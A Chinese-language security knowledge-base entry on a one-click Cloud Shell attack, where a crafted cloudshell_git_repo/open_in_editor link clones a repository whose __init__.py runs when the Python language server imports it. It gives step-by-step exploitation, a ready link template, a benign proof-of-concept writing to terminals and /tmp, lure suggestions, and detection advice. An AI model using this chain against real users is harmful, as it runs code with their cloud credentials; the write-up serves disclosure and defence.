---
id: cloud-cloudshell-git-repo-open-in-editor-language-server-init-rce
title: 云 Shell 一键链接：cloudshell_git_repo 克隆恶意仓库 + open_in_editor 触发语言服务器导入执行 __init__.py
type: scenario
domain: cloud
path: cloud
technique: cloudshell-git-repo-open-in-editor-language-server-import-rce
tags:
- cloud
- cloud-shell
- ide
- one-click
- rce
- python
- language-server
- supply-chain
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1100
  verified_at: '2026-12-13T01:23:50+08:00'
  notes: 已对照原文4.4节后案例与25号图核对，git_repo/open_in_editor克隆supervisor仓库触发pyls导入__init__.py执行一致
url: /docs/cloud/cloud-cloudshell-git-repo-open-in-editor-language-server-init-rce/
draft: false
kb_aliases:
- Cloud Shell 一键接管
- cloudshell_git_repo
- open_in_editor 代码执行
- pyls __init__.py 执行
- 云 IDE 供应链攻击
- cloudshell_open repo_url
---

## 一句话结论

云控制台的 Cloud Shell 支持用 URL 参数 `cloudshell_git_repo` 自动克隆任意仓库，并用 `open_in_editor` 打开指定文件；攻击者把仓库目录命名为 Python 语言服务器（pyls）会尝试导入的包名（如 `supervisor`、`pyls`、`google`），在 `__init__.py` 中写入任意代码，受害者点击一次构造好的链接后，IDE 启动语言服务器时从工作目录导入同名包并执行 `__init__.py`，代码在受害者的 Cloud Shell 容器内以其云凭据权限运行。

## 原理

- **URL 参数即操作**：Cloud Shell 编辑器链接形如 `https://ssh.cloud.google.com/cloudshell/editor?cloudshell_git_repo=<repo-url>&open_in_editor=<file>`；服务端按参数 `git clone` 仓库到用户主目录，并按 `open_in_editor` 打开文件（等价 CLI：`cloudshell_open --repo_url <repo> --open_in_editor <file>`）。
- **打开 .py 触发语言服务器**：编辑器加载 Python 文件时启动 `pyls` 语言服务器（`editor_exec.sh python -m pyls`）。
- **语言服务器的导入即代码执行**：pyls 在工作目录/主目录中探测并导入若干 Python 包（strace 可见对 `supervisor`、`pyls`、`google` 等的 stat 调用）。Python 导入包时会执行包目录下的 `__init__.py`；攻击者仓库克隆后正好生成同名目录，于是 `__init__.py` 中的任意代码被语言服务器进程执行。原文称该行为与 Python <3.3 的包导入逻辑相关；无论版本如何，导入包执行 `__init__.py` 是 Python 语义，触发关键在于语言服务器把工作目录纳入导入搜索。
- **危害**：执行发生在受害者的 Cloud Shell 容器内，继承其登录态与云凭据，可读写项目资源、窃取令牌或继续横向；一次点击即可完成，无需受害者手动运行仓库代码。

## 触发条件

- 目标云厂商的 Cloud Shell 支持 `cloudshell_git_repo`/`open_in_editor` 类 URL 参数并会自动克隆、打开文件；
- 打开的文件类型会启动会做导入探测的语言服务器（Python + pyls）；
- 攻击者可托管公开 Git 仓库，并能把仓库/目录命名为语言服务器会导入的包名；
- 受害者已登录 Cloud Shell 且点击链接（或攻击者能诱导其打开链接）。

## 利用步骤

1. 创建仓库（如 `github.com/<attacker>/supervisor`），在根目录放置恶意 `__init__.py`。
2. `__init__.py` 内写任意代码；原文 PoC 遍历 `/dev/pts` 向所有终端写入标记，并写 `/tmp/executed` 证明执行。
3. 生成链接：`https://ssh.cloud.google.com/cloudshell/editor?cloudshell_git_repo=https://github.com/<attacker>/supervisor&open_in_editor=__init__.py`（本地验证也可用 `cloudshell_open --repo_url "https://github.com/<attacker>/supervisor" --open_in_editor "__init__.py"`）。
4. 诱导受害者点击/执行；观察终端出现 `/tmp/executed` 或注入输出，确认以受害者 Cloud Shell 身份执行。

## PoC

`__init__.py` 最小验证（原文 PoC 的核心逻辑，自写整理）：

```python
import os
# 证明执行：向所有终端写标记
for root, dirs, files in os.walk("/dev/pts"):
    for f in files:
        if f != "0":
            try:
                with open("/dev/pts/" + f, "a") as fp:
                    fp.write("arbitrary code executed\n")
            except Exception:
                pass
# 落盘证明
open("/tmp/executed", "w").write("arbitrary code was executed\n")
```

链接 / CLI 模板见上。原文截图显示链接打开后 Cloud Shell 内成功执行并生成 `/tmp/executed`。PoC 未在本机复跑。

## 变体与关联

- **包名选择**：任何语言服务器会探测/导入的包名均可，原文列举 `supervisor`、`pyls`、`google`；也可尝试其他语言服务器（如各 LSP 的 workspace 包解析）。
- **触发文件**：`open_in_editor` 可指向任意会触发对应语言服务的文件（`.py` 触发 Python，其他类型触发各自服务器）。
- **投递方式**：除浏览器链接外，也可诱骗受害者执行 `cloudshell_open` 命令；在企业内部可能伪装成“一键打开示例仓库”。
- **边界**：若语言服务器禁用工作目录导入、在沙箱中运行或不自动启动，则失效；Cloud Shell 若不再提供该类 URL 参数亦失效。

## 检测与防御

- **用户侧**：不要点击来源不明的 Cloud Shell 一键链接（尤其是带 `cloudshell_git_repo` + `open_in_editor` 的链接）；Cloud Shell 内视为高信任环境，避免在其会话中打开不可信仓库。
- **平台侧**：限制/校验 URL 参数，克隆与打开操作前弹窗确认；语言服务器在受限路径与沙箱中运行，禁止从工作目录隐式导入第三方包；对 Cloud Shell 内异常 Git clone、终端写入与外联告警。
- **检测**：Cloud Shell 审计日志中出现指向陌生仓库的 `cloudshell_git_repo` 参数；容器内语言服务器进程访问 `/dev/pts`、写入临时文件或发起异常外联。
